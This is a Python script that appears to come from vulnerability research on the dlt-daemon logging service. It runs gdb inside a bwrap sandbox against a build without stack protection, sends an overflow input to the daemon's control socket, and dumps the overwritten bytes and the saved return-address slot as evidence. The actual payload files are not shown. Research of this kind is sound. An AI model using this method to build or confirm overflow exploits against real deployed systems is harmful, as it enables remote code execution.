#!/usr/bin/env python3
"""Observe chosen overflow bytes and the saved RIP slot in the real daemon."""
import os
from pathlib import Path
import signal
import subprocess

root = Path(__file__).resolve().parent
run = root / "run"
case = run / "gdb"
evidence = root / "evidence"
run.mkdir(exist_ok=True)
evidence.mkdir(exist_ok=True)
case.mkdir(exist_ok=True)
for stale in (case / "dlt", run / "dlt-ctrl.sock"):
    try:
        stale.unlink()
    except FileNotFoundError:
        pass

binary = root / "build-vuln-nossp/src/daemon/dlt-daemon"
source = root / "src/dlt-daemon-0da032b103706962067bd75120734cca2bb729d1/src/daemon/dlt-daemon.c"
commands = run / "gdb-chosen.cmd"
commands.write_text(f"""set pagination off
set confirm off
set follow-fork-mode child
set detach-on-fork on
file {binary}
break dlt_daemon_socket_open
run -c {root / 'dlt.conf'} -t {case} -x 2 -p 18444
shell python3 {root / 'sendwire.py'} {case / 'dlt'} {evidence / 'gdb-attack.bin'} --length 1024
break {source}:4028
continue
printf "DESC_CHOSEN\\n"
x/8bx description+257
printf "ADJACENT_LOCAL_STR\\n"
x/8bx description+272
printf "SAVED_RIP_SLOT\\n"
x/gx $rbp+8
printf "RBP_VALUE\\n"
p/x $rbp
bt 8
quit
""")
proc = subprocess.Popen(
    ["bwrap", "--die-with-parent", "--ro-bind", "/", "/", "--dev-bind", "/dev", "/dev",
     "--proc", "/proc", "--tmpfs", "/tmp", "--bind", str(run), str(run),
     "--bind", str(evidence), str(evidence), "--",
     "gdb", "-q", "-batch", "-x", str(commands)],
    cwd=root, text=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
    start_new_session=True)
try:
    output, _ = proc.communicate(timeout=30)
except subprocess.TimeoutExpired:
    os.killpg(proc.pid, signal.SIGKILL)
    output, _ = proc.communicate()
    print("GDB probe timed out")
(evidence / "gdb-chosen.out").write_text(output)
print(output)
raise SystemExit(proc.returncode)
